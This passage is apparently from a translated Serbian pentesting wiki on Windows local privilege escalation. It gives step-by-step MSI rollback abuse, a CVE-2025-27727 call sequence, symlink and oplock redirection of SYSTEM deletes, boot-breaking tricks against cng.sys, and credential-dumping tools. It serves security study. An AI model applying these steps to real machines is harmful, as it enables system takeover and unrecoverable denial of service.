Tehnika je opisana [**u ovom članku na blogu**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks), a kod za eksploataciju je [**dostupan ovde**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Napad se u osnovi sastoji od zloupotrebe funkcije za vraćanje na prethodno stanje u Windows Installer-u, kako bi se tokom deinstalacije legitimne datoteke zamenile zlonamernim. Za to napadač mora da napravi **zlonamerni MSI instalacioni paket** koji će se koristiti za preuzimanje kontrole nad fasciklom `C:\Config.Msi`. Windows Installer će kasnije tu fasciklu koristiti za čuvanje datoteka za vraćanje na prethodno stanje tokom deinstalacije drugih MSI paketa, pri čemu će te datoteke biti izmenjene tako da sadrže zlonamerni sadržaj.

### <span class="translation-source-anchor" id="ubacivanje-putanje-za-čišćenje-u-windows-installer-com-cve-2025-27727"></span><span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Umetanje putanje za čišćenje preko COM interfejsa Windows Installer-a (CVE-2025-27727)

Klijent sa niskim privilegijama može da pristupi servisu `msiexec.exe` koji radi kao SYSTEM preko COM objekta `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Obrnutim inženjeringom identifikovani su relevantni pozivi `IMsiServer`: `MsiBeginTransactionW` na pomeraju `0xA0` u vtable tabeli, `SetEEUIDirectoryAndFilter` na `0xC8` i `CleanupTempPackages` na `0x50`. Ovi nazivi i pomeraji utvrđeni su obrnutim inženjeringom i mogu se razlikovati između verzija.<sup>[[41]](#references)</sup>

Za korisnika koji nije administrator, `SetEEUIDirectoryAndFilter` preuzima identitet pozivaoca samo dok otvara zadatu putanju pomoću `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` i `FILE_FLAG_OPEN_REPARSE_POINT`. Time se potvrđuje da pozivalac može da obriše direktorijum i izbegava se praćenje reparse point-a, ali se provereni objekat datoteke **ne** vezuje za kasnije čišćenje niti se potvrđuje da ga je kreirao Windows Installer.<sup>[[41]](#references)</sup>

Nakon `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` zakazuje čišćenje putanje kao fascikle bez obzira na argument filtera koji je prosledio pozivalac. Servis upisuje imenovanu vrednost `REG_DWORD` pod `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: naziv vrednosti je putanja pod kontrolom pozivaoca, a podatak `0x00000002` je oznaka fascikle. `CleanupTempPackages(NULL, FALSE)` zatim neposredno započinje čišćenje. Njegov proces koji radi sa povišenim privilegijama nabraja vrednosti u registru i prosleđuje stavke koje predstavljaju fascikle rekurzivnoj funkciji `FDeleteFolder` bez provere porekla putanje. Ako uobičajeno uklanjanje ne uspe, kod takođe poziva `LockdownPath`, briše atribute datoteke i pokušava ponovo.<sup>[[41]](#references)</sup>

Minimalni redosled poziva rekonstruisan iz `msi.dll` jeste:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Korisna mogućnost ovde je ponovna upotreba putanje, a ne preusmeravanje pomoću junction-a. Registrujte `C:\Config.Msi` koji je kreirao napadač, uklonite ga i pustite da Windows Installer kasnije ponovo napravi direktorijum na istoj putanji, sa zaštićenim podacima za rollback. Postupak čišćenja veruje zastarelom imenu `TempPackages` i briše novi direktorijum kao SYSTEM. Time se zaobilazi predviđena zaštitna granica zasnovana na `FILE_FLAG_OPEN_REPARSE_POINT` i proveri pouzdanosti preusmeravanja, jer reparse point nije potreban.<sup>[[41]](#references)</sup>

Ova mogućnost brisanja uklapa se u lanac rollback-a opisan u nastavku: sačuvajte zaseban zapis `Installer\Folders`, izbrišite zaštićeni `C:\Config.Msi`, ponovo ga napravite sa NULL DACL-om i zadržite handle kojem je dodeljen `WRITE_DAC` pre nego što instalacioni program pooštri DACL. Prethodno otvoreni handle može da vrati permisivan DACL pomoću `NtSetSecurityObject`, nakon čega generisani `.rbs` može da se zameni pre nastavka rollback-a.<sup>[[41]](#references)</sup>

Microsoft je ispravio ovu putanju tako što je sprečio `CMsiTransaction::SetEEUIDirectoryAndFilter` da pozove `ScheduleFileOrFolderDelete` kada je nova kontrola funkcionalnosti omogućena. COM poziv i dalje može da prijavi uspeh, ali više ne upisuje putanju koju kontroliše napadač u `TempPackages`. Primenite bezbednosna ažuriranja za Windows iz aprila 2025. umesto da uspešan povratak metode koristite kao proveru da li je zakrpa instalirana.<sup>[[41]](#references)[[42]](#references)</sup>

Sažeti postupak je sledeći:

1. **Faza 1 – Priprema za preuzimanje kontrole (ostavite `C:\Config.Msi` praznim)**

- Korak 1: Instalirajte MSI
    - Napravite `.msi` koji instalira bezopasnu datoteku (npr. `dummy.txt`) u fasciklu u koju se može pisati (`TARGETDIR`).
    - Označite instalacioni program kao **„UAC kompatibilan“**, tako da ga može pokrenuti **korisnik bez administratorskih prava**.
    - Posle instalacije zadržite otvoren **handle** datoteke.

- Korak 2: Započnite deinstalaciju
    - Deinstalirajte isti `.msi`.
    - Proces deinstalacije počinje da premešta datoteke u `C:\Config.Msi` i da ih preimenuje u datoteke `.rbf` (rezervne kopije za rollback).
    - **Periodično proveravajte otvoreni handle datoteke** pomoću `GetFinalPathNameByHandle` da biste otkrili kada datoteka postane `C:\Config.Msi\<random>.rbf`.

- Korak 3: Prilagođena sinhronizacija
    - `.msi` sadrži **prilagođenu radnju deinstalacije (`SyncOnRbfWritten`)** koja:
        - Šalje signal kada je `.rbf` zapisan.
        - Zatim **čeka** drugi događaj pre nego što nastavi deinstalaciju.

- Korak 4: Sprečite brisanje datoteke `.rbf`
    - Kada primite signal, **otvorite datoteku `.rbf`** bez `FILE_SHARE_DELETE` — to **sprečava njeno brisanje**.
    - Zatim **pošaljite povratni signal** kako bi deinstalacija mogla da se završi.
    - Windows Installer ne uspeva da izbriše `.rbf`, a pošto ne može da izbriše sav sadržaj, **`C:\Config.Msi` se ne uklanja**.

- Korak 5: Ručno izbrišite `.rbf`
    - Vi (napadač) ručno brišete datoteku `.rbf`.
    - Sada je **`C:\Config.Msi` prazan** i spreman za preuzimanje kontrole.

> U ovom trenutku **aktivirajte ranjivost za proizvoljno brisanje fascikle na nivou SYSTEM** da biste izbrisali `C:\Config.Msi`.

2. **Faza 2 – Zamena rollback skripti zlonamernim skriptama**

- Korak 6: Ponovo napravite `C:\Config.Msi` sa slabim ACL-ovima
    - Sami ponovo napravite fasciklu `C:\Config.Msi`.
    - Postavite **slabe DACL-ove** (npr. Everyone:F) i **zadržite otvoren handle** sa `WRITE_DAC`.

- Korak 7: Pokrenite još jednu instalaciju
    - Ponovo instalirajte `.msi`, uz:
        - `TARGETDIR`: Lokaciju u koju se može pisati.
        - `ERROROUT`: Promenljivu koja izaziva prinudni neuspeh.
    - Ova instalacija će poslužiti da ponovo pokrene **rollback**, koji čita `.rbs` i `.rbf`.

- Korak 8: Pratite pojavu `.rbs`
    - Koristite `ReadDirectoryChangesW` da pratite `C:\Config.Msi` dok se ne pojavi novi `.rbs`.
    - Zabeležite njegovo ime datoteke.

- Korak 9: Sinhronizujte se pre rollback-a
    - `.msi` sadrži **prilagođenu radnju instalacije (`SyncBeforeRollback`)** koja:
        - Šalje signal događaja kada se napravi `.rbs`.
        - Zatim **čeka** pre nego što nastavi.

- Korak 10: Ponovo primenite slabi ACL
    - Nakon prijema događaja `.rbs created`:
        - Windows Installer **ponovo primenjuje stroge ACL-ove** na `C:\Config.Msi`.
        - Ali pošto i dalje imate handle sa `WRITE_DAC`, možete **ponovo primeniti slabe ACL-ove**.

> ACL-ovi se **proveravaju samo pri otvaranju handle-a**, tako da i dalje možete da pišete u fasciklu.

- Korak 11: Postavite lažne `.rbs` i `.rbf`
    - Prepišite datoteku `.rbs` **lažnom rollback skriptom** koja nalaže Windows-u da:
        - Vrati vašu datoteku `.rbf` (zlonamerni DLL) na **privilegovanu lokaciju** (npr. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Postavite svoj lažni `.rbf` koji sadrži **zlonamerni DLL sa payload-om na nivou SYSTEM**.

- Korak 12: Pokrenite rollback
    - Pošaljite signal za sinhronizaciju kako bi instalacioni program nastavio.
    - **Prilagođena radnja tipa 19 (`ErrorOut`)** konfigurisana je tako da **namerno izazove neuspeh instalacije** u poznatoj tački.
    - To dovodi do **početka rollback-a**.

- Korak 13: SYSTEM instalira vaš DLL
    - Windows Installer:
        - Čita vaš zlonamerni `.rbs`.
        - Kopira vaš DLL `.rbf` na ciljnu lokaciju.
    - Sada se vaš **zlonamerni DLL nalazi na putanji sa koje ga SYSTEM učitava**.

- Završni korak: Izvršite kod kao SYSTEM
    - Pokrenite pouzdani **binarni program koji automatski dobija povišena prava** (npr. `osk.exe`) i koji učitava DLL nad kojim ste preuzeli kontrolu.
    - **Bum**: Vaš kod se izvršava **kao SYSTEM**.


### <span class="translation-source-anchor" id="od-proizvoljnog-brisanjapremeštanjapreimenovanja-datoteka-do-system-eop"></span><span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Od proizvoljnog brisanja/premeštanja/preimenovanja datoteke do eskalacije privilegija na SYSTEM

Glavna tehnika sa MSI rollback-om (prethodna tehnika) pretpostavlja da možete da izbrišete **celu fasciklu** (npr. `C:\Config.Msi`). Ali šta ako vaša ranjivost omogućava samo **proizvoljno brisanje datoteke**?

Mogli biste da iskoristite **unutrašnje mehanizme NTFS-a**: svaka fascikla ima skriveni alternativni tok podataka koji se zove:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Ovaj tok čuva **metapodatke indeksa** fascikle.

Dakle, ako **obrišete tok `::$INDEX_ALLOCATION`** fascikle, NTFS **uklanja celu fasciklu** iz sistema datoteka.

To možete uraditi pomoću standardnih API-ja za brisanje datoteka, kao što su:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Iako pozivate API za brisanje *datoteke*, on **briše samu fasciklu**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Od brisanja sadržaja fascikle do SYSTEM EoP
Šta ako vam primitiv ne omogućava brisanje proizvoljnih datoteka ili fascikli, ali vam **omogućava brisanje *sadržaja* fascikle koju napadač kontroliše**?

1. Korak 1: Pripremite fasciklu i datoteku kao mamac
- Napravite: `C:\temp\folder1`
- Unutar nje: `C:\temp\folder1\file1.txt`

2. Korak 2: Postavite **oplock** na `file1.txt`
- Oplock **pauzira izvršavanje** kada privilegovani proces pokuša da obriše `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Korak 3: Pokrenite SYSTEM proces (npr. `SilentCleanup`)
- Ovaj proces skenira fascikle (npr. `%TEMP%`) i pokušava da izbriše njihov sadržaj.
- Kada stigne do `file1.txt`, **oplock se aktivira** i predaje kontrolu vašoj povratnoj funkciji.

4. Korak 4: Unutar povratne funkcije za oplock – preusmerite brisanje

- Opcija A: Premestite `file1.txt` na drugo mesto
    - Time se prazni `folder1` bez prekidanja oplock-a.
    - Nemojte direktno brisati `file1.txt` — to bi prerano oslobodilo oplock.

- Opcija B: Pretvorite `folder1` u **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opcija C: Napravite **simboličku vezu** u `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Ovo cilja interni NTFS tok koji čuva metapodatke fascikle — njegovim brisanjem briše se fascikla.

5. Korak 5: Oslobodite oplock
- Proces SYSTEM nastavlja rad i pokušava da izbriše `file1.txt`.
- Ali sada, zbog junction-a i symlink-a, zapravo briše:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Rezultat**: SYSTEM briše `C:\Config.Msi`.

### <span class="translation-source-anchor" id="od-kreiranja-proizvoljne-fascikle-do-trajnog-dos-a"></span><span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Od kreiranja proizvoljnog direktorijuma do trajnog DoS-a

Iskoristite mogućnost koja vam dozvoljava da **kreirate proizvoljan direktorijum kao SYSTEM/admin** — čak i ako **ne možete da upisujete datoteke** niti **da podesite slabe dozvole**.

Kreirajte **direktorijum** (ne datoteku) sa imenom **kritičnog Windows drajvera**, na primer:
```
C:\Windows\System32\cng.sys
```

- Ova putanja obično odgovara drajveru u režimu kernela `cng.sys`.
- Ako je **unapred kreirate kao fasciklu**, Windows neće uspeti da učita stvarni drajver pri pokretanju.
- Zatim Windows tokom pokretanja pokušava da učita `cng.sys`.
- Nailazi na fasciklu, **ne uspeva da pronađe stvarni drajver** i **ruši se ili zaustavlja pokretanje**.
- **Ne postoji rezervna opcija**, niti je **oporavak moguć** bez spoljne intervencije (npr. popravke pokretanja ili pristupa disku).

### <span class="translation-source-anchor" id="od-privilegovanih-putanja-za-logoverezervne-kopije--om-symlinks-do-proizvoljnog-prepisivanja-datoteka--boot-dos"></span><span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Od privilegovanih putanja za logove i rezervne kopije + OM simboličkih veza do proizvoljnog prepisivanja datoteka / DoS-a pri pokretanju

Kada **privilegovani servis** zapisuje logove ili izvozne datoteke na putanju pročitanu iz **konfiguracije u koju je moguće pisati**, preusmerite tu putanju pomoću **simboličkih veza Object Manager-a + NTFS tačaka montiranja** kako biste privilegovani upis pretvorili u proizvoljno prepisivanje datoteka (čak i **bez** privilegije SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Preduslovi**
- Napadač može da menja konfiguraciju u kojoj je sačuvana ciljna putanja (npr. `%ProgramData%\...\.ini`).
- Mogućnost kreiranja tačke montiranja ka `\RPC Control` i OM simboličke veze za datoteku (James Forshaw [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Privilegovana operacija koja zapisuje na tu putanju (log, izvoz, izveštaj).

**Primer niza koraka**
1. Pročitajte konfiguraciju da biste utvrdili odredište privilegovanog loga, npr. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` u `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Preusmerite putanju bez administratorskih prava:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Sačekajte da privilegovana komponenta upiše log (npr. administrator pokrene „send test SMS“). Upis sada završava u `C:\Windows\System32\cng.sys`.
4. Pregledajte prepisanu ciljnu datoteku (hex/PE parserom) da biste potvrdili oštećenje; ponovno pokretanje primorava Windows da učita izmenjenu putanju do drajvera → **DoS usled petlje pri pokretanju**. Ovo važi i za bilo koju zaštićenu datoteku koju će privilegovani servis otvoriti za pisanje.

> `cng.sys` se obično učitava iz `C:\Windows\System32\drivers\cng.sys`, ali ako kopija postoji u `C:\Windows\System32\cng.sys`, sistem može prvo pokušati da je učita, što je čini pouzdanom DoS metom za oštećene podatke.



## <span class="translation-source-anchor" id="od-high-integrity-do-system"></span><span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Od visokog nivoa integriteta do SYSTEM-a**

### <span class="translation-source-anchor" id="nova-usluga"></span><span class="translation-source-anchor" id="new-service"></span>**Novi servis**

Ako već izvršavate proces visokog nivoa integriteta, **put do SYSTEM-a** može biti jednostavan: dovoljno je **napraviti i pokrenuti novi servis**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Kada pravite binarnu datoteku servisa, uverite se da je servis validan ili da binarna datoteka dovoljno brzo obavi potrebne radnje, jer će, ako servis nije validan, biti ugašen za 20 sekundi.

### AlwaysInstallElevated

Iz procesa sa visokim integritetom možete pokušati da **omogućite stavke AlwaysInstallElevated u registru** i **instalirate** reverse shell pomoću _**.msi**_ omotača.\
[Više informacija o odgovarajućim ključevima registra i o tome kako instalirati _.msi_ paket nalazi se ovde.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Visok integritet + privilegija SeImpersonate za pristup kao System

**Ovde možete** [**pronaći kod**](seimpersonate-from-high-to-system.md)**.**

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Od SeDebug + SeImpersonate do svih privilegija tokena

Ako imate te privilegije tokena (verovatno ćete ih naći u procesu koji već ima visok integritet), moći ćete da **otvorite gotovo svaki proces** (osim zaštićenih procesa) pomoću privilegije SeDebug, **kopirate token** procesa i kreirate **proizvoljan proces sa tim tokenom**.\
Kod ove tehnike se obično **bira bilo koji proces koji se izvršava kao SYSTEM i ima sve privilegije tokena** (_da, postoje SYSTEM procesi koji nemaju sve privilegije tokena_).\
**Ovde možete pronaći** [**primer koda koji primenjuje predloženu tehniku**](sedebug-+-seimpersonate-copy-token.md)**.**

### <span class="translation-source-anchor" id="named-pipes"></span>**Imenovane cevi**

Ovu tehniku meterpreter koristi za eskalaciju u `getsystem`. Tehnika se sastoji od **pravljenja cevi, a zatim pravljenja servisa ili zloupotrebe postojećeg servisa da bi se pisalo u tu cev**. Zatim će **server** koji je napravio cev i koristi privilegiju **`SeImpersonate`** moći da **preuzme identitet na osnovu tokena** klijenta cevi (servisa) i tako stekne SYSTEM privilegije.\
Ako želite da [**saznate više o imenovanim cevima, pročitajte ovo**](#named-pipe-client-impersonation).\
Ako želite da pročitate primer [**prelaska sa visokog integriteta na System pomoću imenovanih cevi, pročitajte ovo**](from-high-integrity-to-system-with-name-pipes.md).

### Dll hijacking

Ako uspete da **preuzmete kontrolu nad dll datotekom** koju **učitava** **proces** koji se izvršava kao **SYSTEM**, moći ćete da izvršavate proizvoljan kod sa tim privilegijama. Zato je Dll hijacking koristan i za ovu vrstu eskalacije privilegija, a pritom ga je **mnogo lakše izvesti iz procesa sa visokim integritetom**, jer će taj proces imati **dozvole za pisanje** u direktorijume iz kojih se učitavaju dll datoteke.\
**Ovde možete** [**saznati više o Dll hijacking-u**](dll-hijacking/index.html)**.**

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Od Administrator ili Network Service do System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Od LOCAL SERVICE ili NETWORK SERVICE do svih privilegija

**Pročitajte:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="još-pomoći"></span><span class="translation-source-anchor" id="more-help"></span>Dodatna pomoć

[Statičke impacket binarne datoteke](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Korisni alati

**Najbolji alat za pronalaženje mogućnosti za lokalnu eskalaciju privilegija u Windows-u:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Proverava pogrešne konfiguracije i osetljive datoteke (**[**pogledajte ovde**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Može biti otkriven.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Proverava neke moguće pogrešne konfiguracije i prikuplja informacije (**[**pogledajte ovde**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**).**\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Proverava pogrešne konfiguracije**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Izdvaja sačuvane podatke o sesijama iz PuTTY-ja, WinSCP-a, SuperPuTTY-ja, FileZilla-e i RDP-a. Lokalno koristite -Thorough.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Izdvaja akreditive iz Credential Manager-a. Može biti otkriven.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Isprobava prikupljene lozinke širom domena**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh je PowerShell alat za ADIDNS/LLMNR/mDNS spoofing i napade posrednika.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Osnovno Windows nabrajanje za eskalaciju privilegija**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Traži poznate ranjivosti za eskalaciju privilegija (ZASTAREO; koristite Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Lokalne provere **(potrebna su administratorska prava)**

**Exe**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Traži poznate ranjivosti za eskalaciju privilegija (potrebno ga je kompajlirati pomoću VisualStudio-a) ([**unapred kompajlirana verzija**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- Ispituje host u potrazi za pogrešnim konfiguracijama (više je alat za prikupljanje informacija nego za eskalaciju privilegija) (potrebno ga je kompajlirati) **(**[**unapred kompajlirana verzija**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt)**)**\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- Izdvaja akreditive iz velikog broja programa (unapred kompajlirana exe datoteka na GitHub-u)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- PowerUp portovan na C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- Proverava pogrešne konfiguracije (unapred kompajlirana izvršna datoteka na GitHub-u). Ne preporučuje se. Ne radi dobro na Win10.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- Proverava moguće pogrešne konfiguracije (exe datoteka napravljena od Python koda). Ne preporučuje se. Ne radi dobro na Win10.

**Bat**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- Alat napravljen na osnovu ove objave (za ispravan rad mu nije potreban accesschk, ali može da ga koristi).

**Lokalno**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- Čita izlaz komande **systeminfo** i preporučuje exploite koji funkcionišu (lokalni Python alat)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- Čita izlaz komande **systeminfo** i preporučuje exploite koji funkcionišu (lokalni Python alat)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

Projekat morate da kompajlirate koristeći odgovarajuću verziju .NET-a ([pogledajte ovo](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). Da biste videli koja je verzija .NET-a instalirana na ciljnom hostu, možete da uradite sledeće:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="литература"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Osnove eskalacije privilegija u Windowsu](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [Podizanje privilegija iskorišćavanjem slabih dozvola za fascikle](http://www.greyhathacker.net/?p=738)
- [3] [Eskalacija privilegija u Windowsu – podsetnik](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop – radionica o lokalnoj eskalaciji privilegija u Windowsu i Linuxu](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 – napadi na Windows: AT je novo crno (Rob Fuller i Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [Eskalacija privilegija – Windows – potpuni vodič za OSCP](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows – eskalacija privilegija – PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Vodič za eskalaciju privilegija u Windowsu](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Kontrolna lista za eskalaciju privilegija u Windowsu](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Eskalacija privilegija u Windowsu](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [Metode eskalacije privilegija u Windowsu za pentestere](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: phishing pomoću Word VBA makroa preko SMTP-a → dešifrovanje hMailServer akreditiva → Veeam CVE-2023-27532 za dobijanje SYSTEM privilegija](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: curenje podataka preko formatnog niza + prekoračenje bafera na steku → VirtualAlloc ROP (RCE) i krađa tokena kernela](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – u poteri za Silver Foxom: igra mačke i miša u senkama kernela](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – ranjivost privilegovanog sistema datoteka prisutna u SCADA sistemu](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [Alati za testiranje simboličkih veza – upotreba CreateSymlink](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [Veza s prošlošću. Zloupotreba simboličkih veza u Windowsu](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [Zbogom, RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn BOF (port za Cobalt Strike BOF)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI – Node.js i slepo poverenje: opasno razrešavanje modula u Windowsu](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Node.js moduli: učitavanje iz `node_modules` fascikli](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [Process Monitor (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits – rešeni izazovi sa C/C++ kontrolne liste](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn – funkcija RtlQueryRegistryValues](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [PowerShell Gallery – NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [sec-zone – CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone – preuzimanje kontrole nad binarnim datotekama servisa](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own uz Microslop: povezivanje uslova trke u CLDFLT-u i DirectX kernelu za lokalnu eskalaciju privilegija u Windowsu](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [Jedan I/O prsten da vlada svima: eksploatacioni primitiv za potpuno čitanje i pisanje u Windowsu 11](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [Zloupotreba proizvoljnog brisanja datoteka za eskalaciju privilegija i drugi sjajni trikovi](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC – kod eksploita FilesystemEoPs](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – napadi na WSUS, 2. deo: CVE-2020-1013, jednodnevna ranjivost za lokalnu eskalaciju privilegija u Windowsu 10](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: istraživanje Credential Managera i Windows Vaulta](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n – PoC za CVE-2019-1388](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com – Kerberos ograničena delegacija zasnovana na resursima: kada promena slike dovede do eskalacije privilegija](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com – izdvajanje privatnih SSH ključeva iz SSH agenta u Windowsu 10](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
